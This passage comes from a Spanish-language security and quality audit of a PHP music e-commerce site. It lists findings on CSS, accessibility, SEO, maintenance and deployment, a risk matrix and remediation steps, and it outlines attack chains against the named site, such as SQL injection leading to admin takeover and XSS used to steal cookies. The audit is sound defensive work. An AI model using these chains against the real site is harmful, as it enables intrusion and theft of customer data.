- **Verificación:** reducción medible del número de atributos `style` y del tamaño del HTML.

#### CSS-003 — Uso abusivo de `!important`
- **Categoría:** CSS · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `bootstrap.min.css` (68), `estiloFirelink3.css` (27), `estiloFirelink1.css` (8), `style.css` (3), además de los inline con `!important`.
- **Evidencia:** conteo por archivo (§13.1).
- **Análisis:** es el síntoma de una guerra de especificidad: al no haber convención, cada corrección se impone por la fuerza, lo que hace que la siguiente corrección requiera aún más fuerza.
- **Impacto:** CSS imposible de razonar y de mantener.
- **Recomendación:** eliminar los `!important` propios (no los de Bootstrap) y sustituirlos por selectores con especificidad controlada.
- **Verificación:** 0 `!important` en hojas propias.

#### CSS-004 — CSS inválido en el generador
- **Categoría:** CSS · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `estilos.php` — regla `.tipografia_menu2 { … color:!important; … }`.
- **Evidencia:** propiedad con `!important` y sin valor; el navegador descarta la declaración.
- **Análisis:** regla que nunca se aplicará; probablemente un valor eliminado por accidente.
- **Impacto:** cosmético y confuso.
- **Recomendación:** corregir o eliminar la regla; validar el CSS con una herramienta (p. ej. `stylelint`).
- **Verificación:** 0 errores al validar la hoja con un validador CSS.

#### CSS-005 — Sin sistema de diseño
- **Categoría:** CSS · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P3
- **Ubicación:** 47 repeticiones de `#244e58` en PHP; colores y tamaños dispersos en `estilos.php` y en las hojas de Firelink.
- **Evidencia:** conteo de la cadena `#244e58` en archivos PHP.
- **Análisis:** no existen variables CSS ni archivo de tokens; el color institucional se repite en tres capas (PHP, hoja y plantilla).
- **Impacto:** cambiar la identidad visual requiere decenas de ediciones y es propenso a olvidos.
- **Recomendación:** definir variables (`--color-primary: #244e58;`) y reemplazar los valores; el `README.md` ya propone esta práctica.
- **Verificación:** el color aparece una sola vez en el código.

### 18.9 Registro detallado — Accesibilidad

#### ACC-001 — Ausencia de `<h1>` y jerarquía rota
- **Categoría:** Accesibilidad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** 15 de 16 páginas públicas sin `<h1>`; `pago.php` con 3.
- **Evidencia:** conteo de `<h1` por archivo (§13.3). En `index.php` el título de sección es un `<p class="subtitulo_carrusel_index">` (`:309,362,417,465`).
- **Análisis:** sin `<h1>` ni jerarquía, los lectores de pantalla no pueden construir un índice de la página; también se pierde la señal semántica para buscadores.
- **Impacto:** navegación asistida deficiente y peor estructura semántica.
- **Recomendación:** un `<h1>` por página con el nombre del artista/álbum o de la sección; `<h2>` para las secciones del inicio; convertir los `p.subtitulo_*` en encabezados y conservar la clase para el estilo.
- **Verificación:** un solo `<h1>` por página y jerarquía sin saltos (validable con axe).

#### ACC-002 — `lang="en"` en un sitio en español
- **Categoría:** Accesibilidad · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** más de 30 archivos, p. ej. `login.php:87`, `carrito.php:125`, `catalogo.php:156` (este ya en `es`).
- **Evidencia:** §13.3.
- **Análisis:** el atributo declarado determina la pronunciación del sintetizador y la segmentación del texto. Declarar inglés en contenido español degrada la lectura asistida.
- **Impacto:** accesibilidad y SEO internacional.
- **Recomendación:** `lang="es"` en todas las páginas públicas y `lang="es-MX"` si se desea precisión regional.
- **Verificación:** todas las páginas declaran `es`.

#### ACC-003 — Imágenes sin texto alternativo
- **Categoría:** Accesibilidad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** 29 de 34 `<img>` en páginas públicas sin `alt`; ejemplos `index.php:340` (`alt=""` incorrecto por ser contenido), `:390`, `:444`, `:493`.
- **Evidencia:** conteo por expresión regular sobre 16 páginas públicas.
- **Análisis:** las portadas son contenido, no decoración: sin `alt` el lector de pantalla anuncia la URL del archivo, y en búsqueda de imágenes se pierde la asociación artista-álbum.
- **Impacto:** contenido principal inaccesible y peor SEO de imágenes.
- **Recomendación:** `alt="{artista} — {álbum} (portada)"`; reservar `alt=""` para imágenes puramente decorativas.
- **Verificación:** 0 `<img>` de contenido sin `alt` descriptivo.

#### ACC-004 — Etiquetas de formulario sin asociación
- **Categoría:** Accesibilidad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `login.php:184-198` (`<label>` sin `for` e inputs con `id=""`); otros formularios con `for=""`.
- **Evidencia:** 93 `<label for="…">` en el árbol, varios con `for` vacío; los inputs carecen de `id`.
- **Análisis:** sin asociación, el lector anuncia «campo de edición» sin nombre; tampoco es posible enfocar con `label`.
- **Impacto:** formularios inoperables con lector de pantalla, incluido el de inicio de sesión.
- **Recomendación:** `id` único por campo y `for` coincidente; añadir `autocomplete` (`username`, `current-password`).
- **Verificación:** cada input tiene etiqueta asociada (validable con axe).

#### ACC-005 — Actualizaciones dinámicas sin `aria-live`
- **Categoría:** Accesibilidad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `bienvenida.php:234`, `direcciones_envio.php:310,318`, `cuenta.php:238`, y los `.load()` de búsqueda.
- **Evidencia:** los contenedores reciben contenido nuevo con `.load()` sin `role="status"`, `aria-live` ni gestión de foco.
- **Análisis:** un usuario con lector de pantalla no percibe que el contenido cambió; los modales no devuelven el foco al elemento de origen.
- **Impacto:** funcionalidad clave inutilizable de forma asistida (selección de dirección de envío, ticket).
- **Recomendación:** `aria-live="polite"` en la región de resultados, `role="dialog"` con gestión de foco, y anuncio del número de resultados.
- **Verificación:** prueba con lector de pantalla que anuncie la carga del modal y de los resultados.

#### ACC-006 — Foco visible y contraste no verificados
- **Categoría:** Accesibilidad · **Estado:** **Pendiente de verificación** · **Severidad:** Media · **Prioridad:** P3
- **Ubicación:** hojas de estilo de plantilla y `estilos.php`.
- **Evidencia:** se observan reglas de tipo `outline:none` en hojas de plantillas y combinaciones `#244e58` sobre blanco y blanco sobre `#244e58` en textos pequeños (11 px en los formularios del panel), pero **no se pudo renderizar** el sitio.
- **Análisis:** sin navegador no puede determinarse si el foco es visible en todos los controles ni si los contrastes cumplen el mínimo de 4.5:1 (texto normal) o 3:1 (texto grande).
- **Impacto:** potencial incumplimiento de WCAG 2.1/2.2 en los criterios 1.4.3 y 2.4.7.
- **Recomendación:** medir con una herramienta de contraste las 8 combinaciones institucionales; asegurar `:focus-visible` con contorno de al menos 2 px.
- **Verificación:** recorrido completo con teclado y medición de contraste documentada por combinación.

### 18.10 Registro detallado — SEO

#### SEO-001 — Sin `robots.txt` ni `sitemap.xml`
- **Categoría:** SEO · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** raíz del sitio.
- **Evidencia:** `Test-Path robots.txt` → `False`; `Test-Path sitemap.xml` → `False`; no existe generador (`sitemap_generator.php` es mencionado en el `README.md:115` pero no existe).
- **Análisis:** sin `robots.txt` no se pueden excluir directorios sensibles ni declarar el sitemap; sin sitemap, las ~1 500 fichas de producto dependen exclusivamente del rastreo por enlaces. Además, sería el lugar natural para bloquear `script_BD/`, `Connections/` y `Plantillas/`.
- **Impacto:** descubrimiento incompleto del catálogo y falta de control sobre lo indexable.
- **Recomendación:** generar `robots.txt` estático con `Disallow` para directorios internos y referencia al sitemap; generar `sitemap.xml` por proceso programado a partir de `productos` (`prendido=1`) incluyendo fichas, artistas y géneros.
- **Verificación:** `robots.txt` y `sitemap.xml` responden 200; el sitemap valida y contiene las fichas publicadas.

#### SEO-002 — Sin canónicas, Open Graph ni datos estructurados
- **Categoría:** SEO · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** todos los `<head>`; representativo `producto_detalle.php:232-270`.
- **Evidencia:** 0 `<link rel="canonical">`, 0 `property="og:*"`, 0 `application/ld+json`.
- **Análisis:** el sistema tiene todos los datos necesarios (artista, álbum, descripción, carátula, fecha, enlaces a plataformas) pero no los expone. Las fichas comparten un `head` genérico.
- **Impacto:** las comparticiones en redes no muestran imagen ni título; se pierden resultados enriquecidos; la canónica es necesaria por SEO-004.
- **Recomendación:** añadir un generador de metadatos compartido que emita `canonical`, `og:title/description/image/type`, `twitter:card` y `JSON-LD` `MusicAlbum` con `byArtist`, `datePublished`, `image` y `sameAs`.
- **Verificación:** validador de datos estructurados sin errores y previsualización correcta al compartir una ficha.

#### SEO-003 — Metadescripciones vacías
- **Categoría:** SEO · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `producto_detalle.php:244`, `catalogo.php:166`, `generos.php:107`, `busqueda.php:123`, `contacto.php:62`, `carrito.php:132`, entre otras; solo `index.php:195` y `digital.php:12` tienen contenido.
- **Evidencia:** patrón `content=""` en todas las páginas de contenido (§14.3).
- **Análisis:** el motor de búsqueda generará fragmentos arbitrarios; se desaprovecha `productos.descripcion`, que ya existe.
- **Impacto:** menor tasa de clic desde los resultados.
- **Recomendación:** derivar la descripción de `descripcion`/`artista`+`album`+`género`, truncada a ~155 caracteres.
- **Verificación:** cada página de contenido devuelve una descripción no vacía y única.

#### SEO-004 — *Slug* ignorado: variantes infinitas de la misma ficha
- **Categoría:** SEO · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** `.htaccess:32-34` (`RewriteRule ^producto_detalle/([0-9]+) producto_detalle.php?id_producto=$1`), sin ancla `$`; generación del enlace en `index.php:340`, `producto_detalle.php:220`.
- **Evidencia:** la regla captura el prefijo, de modo que `/producto_detalle/5/cualquier-texto`, `/producto_detalle/5/a` y `/producto_detalle/5` devuelven el mismo contenido con `200`. El `id` se obtiene del segmento numérico; el slug solo se usa para la redirección interna.
- **Análisis:** el *slug* se genera (`strtr` con tabla de reemplazo) pero **no se valida ni se compara** con el producto; además la `strtr` de `index.php:332-333` produce cadenas con `_` en lugar de `-` y no elimina puntuación.
- **Impacto:** contenido duplicado a escala ilimitada, dilución de señales y riesgo de que se indexen variantes con parámetros.
- **Recomendación:** añadir `canonical` a la ficha, anclar la regla (`/producto_detalle/([0-9]+)/?$`) y redirigir 301 al slug canónico cuando no coincida; generar el slug una sola vez y almacenarlo en la base.
- **Verificación:** una variante de slug devuelve 301 a la canónica; `canonical` presente y autorreferente.

#### SEO-005 — Tratamiento del 404 no verificado
- **Categoría:** SEO · **Estado:** **Pendiente de verificación** · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `.htaccess` (sin `ErrorDocument`), sin `404.php`.
- **Evidencia:** no existe página de error personalizada ni directiva `ErrorDocument`; no se pudo comprobar el código de estado que devuelve el servidor para una ruta inexistente.
- **Análisis:** si el servidor devuelve `200` con una página genérica (*soft 404*), el buscador indexará URLs vacías. Con las reglas actuales, rutas como `/catalogo/xyz` podrían resolverse a `catalogo.php` si se añadieran patrones laxos.
- **Impacto:** indexación de páginas sin contenido.
- **Recomendación:** definir `ErrorDocument 404 /404.php`, con contenido útil (buscador y enlaces a géneros) y código 404 real.
- **Verificación:** `curl -I https://<sitio>/ruta-inexistente` debe devolver `404`.

#### SEO-006 — Títulos genéricos y duplicados
- **Categoría:** SEO · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `admin_nuevo_producto.php:231`, `admin_nuevo_otro.php:220`, `admin_nuevo_firelinkPlaylist.php:182`, `admin_ver_producto.php:328` (todos «Ver Producto»); `categorias.php:5` y `sdss.php:50` («Documento sin título»); `otros.php:99` («Merchandisign»).
- **Evidencia:** §14.3.
- **Análisis:** títulos de plantilla no adaptados; en las páginas públicas, `catalogo`/`genéros` no incluyen el criterio activo (categoría o género), por lo que todas las variantes comparten título.
- **Impacto:** menor relevancia y peor experiencia en resultados.
- **Recomendación:** títulos únicos con el criterio activo (`Catálogo — Vinil | Fonarte Latino`); eliminar los archivos sin función.
- **Verificación:** 0 títulos duplicados entre páginas con contenido.

#### SEO-007 — Favicon por HTTP y archivos vacíos
- **Categoría:** SEO · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** más de 40 archivos con `href="http://www.fonartelatino.com/img/favicon.png"` (`login.php:90`, `admin_home.php:54`, `carrito.php:128`); `favicon.ico` y `favicon.gif` con **0 bytes**.
- **Evidencia:** §11.13 y §6.3; tamaño 0 verificado en el listado.
- **Análisis:** el sitio en HTTPS solicita un recurso por HTTP (contenido mixto, que los navegadores bloquean o degradan) y los archivos de favicon por defecto están vacíos, por lo que `/favicon.ico` devuelve un archivo de 0 bytes.
- **Impacto:** errores en consola, pérdida de icono en pestañas y marcadores móviles, y una petición insegura en cada carga.
- **Recomendación:** favicon local con `rel="icon"` relativo; `favicon.ico` válido o eliminación del archivo vacío; `apple-touch-icon`.
- **Verificación:** 0 peticiones `http://` en la consola; favicon visible en todas las páginas.

### 18.11 Registro detallado — Mantenibilidad

#### MNT-001 — 119 archivos PHP en la raíz sin organización
- **Categoría:** Mantenibilidad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** raíz del proyecto.
- **Evidencia:** 119 archivos `.php` con seis prefijos funcionales distintos (`admin_`, `ajax_`, `js_`, `mail_`, `pago_`, `sube_foto_`) y decenas sin prefijo, todos en el mismo nivel, mezclados con imágenes, hojas de cálculo, documentos y configuraciones.
- **Análisis:** el sistema de archivos se usa como espacio de nombres. No hay forma de saber qué archivos forman un módulo sin leerlos.
- **Impacto:** incorporación lenta de nuevos desarrolladores y dificultad para delimitar el impacto de un cambio.
- **Recomendación:** mover a carpetas por dominio (`admin/`, `shop/`, `mail/`, `api/`, `lib/`) manteniendo las URLs públicas con reglas de reescritura; empezar por los 11 endpoints y los 22 archivos administrativos, que ya están agrupados por prefijo.
- **Verificación:** las URLs públicas actuales siguen respondiendo tras la reorganización.

#### MNT-002 — Duplicación masiva de código y metadatos
- **Categoría:** Mantenibilidad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** `GetSQLValueString` ×66; `isAuthorized` ×22; bloques `<head>` ×~40; `mail_*.php` (9) + `email_*.php` (4) + `prueba.php`; bloques `SELECT` de `productos` ×5.
- **Evidencia:** §15.1.
- **Análisis:** la duplicación es el mecanismo por el cual los defectos se multiplican y las correcciones no llegan a todos los puntos (SEC-019 comentado en 60 archivos es el ejemplo más claro).
- **Impacto:** cada cambio de política requiere auditorías manuales de exhaustividad.
- **Recomendación:** centralizar en archivos compartidos y establecer como criterio de aceptación que no se añadan nuevas copias.
- **Verificación:** conteo de definiciones = 1 por función; revisión de código que rechace nuevas copias.

#### MNT-003 — Sin pruebas, CI ni análisis estático
- **Categoría:** Mantenibilidad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** repositorio completo.
- **Evidencia:** 0 archivos de prueba para la aplicación; 0 workflows (`.github/` inexistente); 0 configuración de PHPStan/Psalm/ESLint/Prettier; `phpunit.xml` solo dentro de una plantilla de terceros.
- **Análisis:** el único control automatizable es `php -l`, que ya reveló dos defectos que llevaban tiempo en producción (PHP-001 se detectaría con una simple ejecución; PHP-002, con lint).
- **Impacto:** los defectos se descubren por reporte de usuario; cualquier refactorización es de alto riesgo.
- **Recomendación:** incorporar (1) lint en un *hook* de pre-commit, (2) PHPStan nivel 5 sobre los archivos nuevos, (3) un conjunto mínimo de pruebas de humo con `curl` sobre las 12 rutas críticas, (4) un workflow de CI que ejecute lint + humo.
- **Verificación:** un *pull request* que introduce un error de sintaxis o rompe una ruta crítica queda bloqueado automáticamente.

#### MNT-004 — Archivos de respaldo, prueba y andamiaje en producción
- **Categoría:** Mantenibilidad · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P1
- **Ubicación:** `ajax_contenido_selecciona_dir_RESPALDO.php`, `pago_paypal_RESPALDO.php`, `mail_confirmacion_compra_respaldo.php`, `mail_gracias_registro_respaldo.php`, `menu_RESPALDO_BUSCADOR.php`, `email_respaldo.php`, `prueba.php`, `pruebas.php`, `blank.php`, `blank_2.php`, `sdss.php`, `p.php`, `version.php`, `valida_psw.php`, `funciones.js`, `js/index.php`, `js/prueba.js`.
- **Evidencia:** listado de la raíz. El `.gitignore` los excluye, pero **ignorar no es eliminar**: siguen presentes en el árbol servido (y varios ya estaban rastreados).
- **Análisis:** los archivos `_RESPALDO` contienen versiones antiguas de endpoints con las mismas vulnerabilidades y sin autenticación: **duplican la superficie de ataque** y no reciben correcciones.
- **Impacto:** superficie de ataque ampliada (p. ej. `ajax_contenido_selecciona_dir_RESPALDO.php` acepta las mismas operaciones que el original) y confusión sobre qué archivo está en uso.
- **Recomendación:** eliminar del *webroot*; el control de versiones es el mecanismo de respaldo.
- **Verificación:** ninguna ruta `*RESPALDO*`, `prueba*`, `blank*` responde 200.

#### MNT-005 — Código muerto y comentado extenso
- **Categoría:** Mantenibilidad · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** bloques comentados de 50-100 líneas en `admin_nuevo_producto.php:181-208`, `admin_ver_producto.php:275-305`, `index.php:229-277`, `:290-301`, `:512-565`; segunda definición de funciones (PHP-003); `mysql_free_result` comentado en `js_desplega_art.php:257`.
- **Evidencia:** §8.2 y §15.1.
- **Análisis:** el código comentado oculta duplicados y hace difícil distinguir lo que se ejecuta. En `admin_precios.php` la duplicación de `GetSQLValueString` es precisamente lo que hace que el `mysql_real_escape_string` activo quede inerte.
- **Impacto:** riesgo de «reactivar» código obsoleto y de auditorías incompletas.
- **Recomendación:** eliminar el código muerto; Git conserva el historial.
- **Verificación:** 0 bloques de más de 10 líneas comentadas con código.

#### MNT-006 — Documentación contradictoria
- **Categoría:** Mantenibilidad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `README.md`, `CHANGELOG.md`, `implementation_plan.md`, `implementation_plan_fase1.md`, `implementation_plan_v2.md`, `pasos.txt`, `Documento_Ejecutivo_Modernizacion_Fonarte_Latino.docx`.
- **Evidencia:** ARC-004; `pasos.txt` refiere un `proyectoeventos.sql` que no existe; el CHANGELOG marca «En progreso» tareas no iniciadas; tres planes de implementación con jerarquía confusa (uno de ellos solo redirige a otro).
- **Análisis:** hay **más documentación que ejecución**, y las contradicciones entre documentos impiden saber cuál es la fuente de verdad.
- **Impacto:** planificación sobre supuestos falsos y pérdida de credibilidad del proceso de documentación.
- **Recomendación:** un único `README.md` con el estado real, un `ROADMAP.md` con el objetivo y un `CHANGELOG.md` con cambios efectivamente desplegados; archivar el resto.
- **Verificación:** un único documento de estado y coherencia entre lo afirmado y el árbol.

### 18.12 Registro detallado — Operación y despliegue

#### OPS-001 — Despliegue manual por FTP sin artefacto ni migraciones
- **Categoría:** Operación · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** `README.md:194-231`.
- **Evidencia:** siete pasos manuales por FTP/SFTP, incluida la edición de `conexion.php` y `rutas_absolutas.php` **en el servidor**; importación de cambios de BD «a mano» en phpMyAdmin (§17.3).
- **Análisis:** no hay artefacto reproducible ni historial de lo desplegado; la configuración se edita fuera del control de versiones. Es la causa de la posible divergencia entre repositorio y producción (§16.1), que impide afirmar qué código se ejecuta realmente.
- **Impacto:** imposibilidad de auditar el artefacto servido, de revertir con seguridad y de reproducir un entorno.
- **Recomendación:** adoptar un despliegue por artefacto (empaquetado del árbol sin archivos de desarrollo) con configuración por variables de entorno; introducir migraciones numeradas; definir un procedimiento de *rollback*.
- **Verificación:** un despliegue completo desde cero produce un entorno funcional sin editar archivos a mano.

#### OPS-002 — `.htaccess` sin cabeceras de seguridad
- **Categoría:** Operación · **Estado:** **Probable** · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `.htaccess:1-42`.
- **Evidencia:** no contiene `Header set Strict-Transport-Security`, `X-Content-Type-Options`, `X-Frame-Options`, `Content-Security-Policy`, `Referrer-Policy`, `Permissions-Policy`; tampoco `Options -Indexes`, `mod_deflate` ni `mod_expires`.
- **Análisis:** las cabeceras podrían estar configuradas globalmente en el hosting, de ahí la clasificación. Si no lo están: el panel es embebible en un iframe (*clickjacking*), no hay defensa en profundidad contra XSS (CSP) ni forzado de HTTPS en visitas posteriores (HSTS).
- **Impacto:** explotación más sencilla de SEC-014/SEC-015 y riesgo de *clickjacking* sobre acciones administrativas.
- **Recomendación:** añadir las cabeceras, empezando por `X-Frame-Options: SAMEORIGIN`, `X-Content-Type-Options: nosniff` y `Referrer-Policy: strict-origin-when-cross-origin`; HSTS con un `max-age` inicial corto; CSP en modo `Report-Only` antes de aplicarla.
- **Verificación:** `curl -I` muestra las cabeceras; escáner de cabeceras sin hallazgos altos.

#### OPS-003 — Repositorio Git dentro del *webroot*
- **Categoría:** Operación · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** `.git/` en la raíz del sitio (~1 115 MB).
- **Evidencia:** el directorio existe en el *document root* y se despliega junto con el resto (el `.htaccess` no lo excluye).
- **Análisis:** además del riesgo de exposición (SEC-022), implica que se publican ~1.1 GB de historial y que cualquier operación de Git en el servidor puede dejar archivos temporales servibles (`index.lock`, objetos sueltos legibles si se conoce el hash).
- **Impacto:** exposición de código e historial; consumo de espacio; despliegues inconsistentes.
- **Recomendación:** desplegar solo el contenido del proyecto; si debe existir Git en el servidor, situarlo fuera del *document root*.
- **Verificación:** `/.git/` no es accesible y el árbol desplegado no contiene el directorio.

#### OPS-004 — Sin observabilidad
- **Categoría:** Operación · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** todo el árbol.
- **Evidencia:** 0 `error_log`/`syslog`; 0 `try/catch`; 267 `die(mysqli_error())`; sin monitorización, sin alertas, sin APM; la analítica declarada en el README (`includes/analytics.php`) no existe.
- **Análisis:** los defectos confirmados en este dictamen —incluido un error fatal en el inicio— **no generarían ninguna alerta** al equipo. El sistema es ciego a sus propios fallos.
- **Impacto:** tiempo de detección indefinido; imposibilidad de diagnosticar incidentes pasados (incluida una posible explotación de SEC-006).
- **Recomendación:** activar `log_errors` con ruta fuera del *webroot*; registrar errores propios con contexto (ruta, usuario, identificador de pedido, sin datos sensibles); añadir comprobación externa de disponibilidad y alertas; conservar registros al menos 90 días.
- **Verificación:** un error provocado aparece en el registro con contexto; una caída simulada genera una alerta.

#### OPS-005 — Sin estrategia de respaldo ni restauración
- **Categoría:** Operación · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** repositorio completo; `bin/` (solo `contact_me.php`).
- **Evidencia:** no hay script de respaldo, ni documentación de respaldo/restauración, ni evidencia de copias programadas; el único artefacto es el dump público y desactualizado (DB-007).
- **Análisis:** el sistema soporta pedidos y datos personales sin plan de recuperación. Además, la corrección recomendada para SEC-005 (retirar el dump) eliminaría el único respaldo existente si no se crea otro antes.
- **Impacto:** pérdida de datos irreversible ante un fallo, un borrado accidental o un compromiso.
- **Recomendación:** respaldo diario de la base (fuera del *webroot*, cifrado) y semanal de `img/`; retención escalonada (7 diarios, 4 semanales, 12 mensuales); **prueba de restauración documentada** trimestral; registrar el resultado.
- **Verificación:** restauración completa en un entorno de pruebas a partir del respaldo, con verificación de conteos de filas y de integridad de imágenes.

#### OPS-006 — Tareas programadas declaradas que no existen
- **Categoría:** Operación · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `README.md:224-231`; `bin/` (solo `contact_me.php`).
- **Evidencia:** `check_streaming_links.php` y `cleanup_carrito.php` no existen en `bin/` (que solo contiene `contact_me.php`); no hay ninguna configuración de cron en el repositorio. La vigencia del cupón **sí** se valida en uso (`pago.php:141-146`), pero no existe proceso que marque `cupon.estatus` como no disponible al vencer, ni que depure carritos inactivos, pedidos atascados en estado «ESTA COMPRANDO» o sesiones temporales `CARRITO_TEMP`.
- **Análisis:** hay procesos de negocio que deberían ser automáticos y no lo son. La validación en el *checkout* evita aplicar un cupón vencido, pero no impide que siga figurando como `DISPONIBLE` ni libera los cupones asociados a pedidos abandonados (`cupon.usado_por_pedido`).
- **Impacto:** acumulación de datos basura, cupones vencidos visibles como válidos y ausencia de mantenimiento automático.
- **Recomendación:** implementar los procesos como scripts CLI idempotentes en `bin/` y programarlos; empezar por la expiración de cupones (impacto económico directo).
- **Verificación:** un cupón con `vencimiento` anterior a hoy deja de aplicarse; los carritos inactivos se depuran.

## 19. Matriz de riesgos priorizada

### 19.1 Criterios aplicados

| Nivel | Severidad | Probabilidad | Exposición |
|---|---|---|---|
| **Crítica** | Compromiso de infraestructura, datos personales o control administrativo; pérdida económica directa | **Alta**: explotable desde Internet sin credenciales y con técnicas triviales | Riesgo inaceptable; exige contención en horas |
| **Alta** | Afecta a una parte esencial del funcionamiento o a la seguridad con condiciones fácilmente alcanzables | **Media**: requiere conocer una ruta o tener una sesión | Riesgo inaceptable a medio plazo |
| **Media** | Impacto significativo pero condicionado | **Baja**: requiere condiciones específicas o acceso previo | Riesgo tolerable con plan |
| **Baja** | Defecto de alcance limitado o mejora | — | Aceptable; *backlog* |

**Nota sobre urgencia frente a severidad:** la severidad es técnica; la urgencia operativa puede
diferir. Ejemplo explícito: **PERF-001** (imágenes) es severidad Alta pero urgencia media porque
no rompe nada; **SEC-004** (secretos de captcha) es severidad Alta pero urgencia **inmediata**
porque su explotación ya está habilitada por la publicación del repositorio.

### 19.2 Matriz

| Riesgo | Hallazgos asociados | Severidad | Probabilidad | Exposición | Urgencia |
|---|---|---|---|---|---|
| Compromiso total de infraestructura por secretos publicados | SEC-001, SEC-002, SEC-003, SEC-022 | Crítica | **Alta** | Máxima | Inmediata |
| Exfiltración de datos personales | SEC-005, SEC-011, SEC-013, SEC-023 | Crítica | **Alta** | Máxima | Inmediata |
| Toma de control del panel administrativo | SEC-006, SEC-008, SEC-015, SEC-019 | Crítica | **Alta** | Máxima | Inmediata |
| Modificación anónima del catálogo y de pedidos | SEC-009, SEC-010, SEC-012, SEC-018 | Crítica | **Alta** | Máxima | Inmediata |
| Fraude económico (precio manipulado, pedidos aprobados) | SEC-017, SEC-010, DB-006 | Crítica | **Alta** | Alta | Inmediata |
| Indisponibilidad del sitio en PHP moderno | PHP-001, PHP-002, PHP-003, MNT-007 | Crítica | **Alta** | Alta | Inmediata |
| Ejecución de código en el navegador del administrador | SEC-014, SEC-015, SEC-016, JS-005 | Alta | Media | Alta | 1-2 semanas |
| Escritura arbitraria de archivos | SEC-020 | Alta | Media | Media | 1-2 semanas |
| Pérdida de datos sin recuperación posible | OPS-005, DB-007 | Alta | Media | Alta | 1-2 semanas |
| Divergencia entre repositorio y producción | OPS-001, ARC-003, §16.1 | Alta | **Alta** | Alta | 1-2 semanas |
| Inyecciones residuales por la causa raíz no eliminada | SEC-019, SEC-012 | Alta | **Alta** | Alta | Inmediata |
| Degradación del rendimiento con el crecimiento | DB-002, DB-003, PERF-001, PERF-003, PERF-004 | Alta | Media | Media | 1-2 meses |
| Pérdida de visibilidad en buscadores | SEO-001, SEO-002, SEO-003, SEO-004 | Media | Media | Media | 1-2 meses |
| Inaccesibilidad para usuarios con discapacidad | ACC-001 a ACC-005 | Media | Media | Media | 1-2 meses |
| Regresión al modificar el sistema | ARC-001, ARC-002, MNT-003 | Alta | **Alta** | Media | 1-2 semanas |
| Incidentes no detectados | OPS-004 | Alta | **Alta** | Media | 1-2 meses |

### 19.3 Escenarios de riesgo compuesto (los más probables en la práctica)

1. **Cadena A — de visitante anónimo a administrador:**
   `SEC-012` (inyección en `catalogo.php`) → lectura de `usuarios.psw` en claro (`SEC-008`) →
   acceso al panel (`SEC-006` o credenciales) → modificación de precios y pedidos (`SEC-009`,
   `SEC-010`). **No requiere ningún conocimiento previo del sistema.**
2. **Cadena B — de visitante anónimo a datos de clientes:**
   `SEC-011` (enumeración de `id_pedido`) → nombre, correo, teléfono y dirección de todos los
   clientes; o bien `SEC-013` (un solo `POST`) → histórico completo de pedidos.
3. **Cadena C — de cliente registrado a administrador:**
   registro con nombre malicioso (`SEC-015` entrada) → pedido → apertura del ticket por el
   administrador → ejecución de script (`JS-005`) → robo de cookie (sin `HttpOnly`, `SEC-021`).
4. **Cadena D — pérdida de negocio sin atacante:**
   cambio de versión de PHP en el hosting → error fatal en el inicio (`PHP-001`) → sin monitorización
   (`OPS-004`) el fallo tarda en detectarse → sin respaldo probado (`OPS-005`), la recuperación es
   manual e incierta.

---

## 20. Plan de remediación

Estructura: **Fase 0** (contención, 24-48 h) · **Fase 1** (estabilización, 1-2 semanas) ·
**Fase 2** (rendimiento y datos, 1-2 meses) · **Fase 3** (mantenibilidad, 1-2 meses) ·
**Fase 4** (calidad transversal, continuo). El esfuerzo se expresa como **pequeño / mediano /
grande**, sin horas, porque no se dispone de información sobre el tamaño del equipo ni de las
condiciones de trabajo.

### 20.1 Fase 0 — Correcciones urgentes

| # | Hallazgo | Acción | Prioridad | Depende de | Riesgo de implementación | Esfuerzo | Criterio de aceptación | Prueba de regresión |
|---|---|---|---|---|---|---|---|---|
| 0.1 | SEC-001, SEC-002, SEC-003, SEC-004 | **Rotar** todas las credenciales expuestas (hosting, BD producción y prueba, correo, GitHub, reCAPTCHA) y **regenerar** los códigos de doble factor | P0 | — | Bajo (procedimiento administrativo) | Pequeño | Las credenciales antiguas ya no autentican | Intento de conexión con las credenciales antiguas debe fallar |
| 0.2 | SEC-001, SEC-002, SEC-005, SEC-022 | **Privatizar** el repositorio remoto | P0 | 0.1 | Bajo | Pequeño | La URL pública devuelve 404 sin autenticación | `curl` anónimo → 404 |
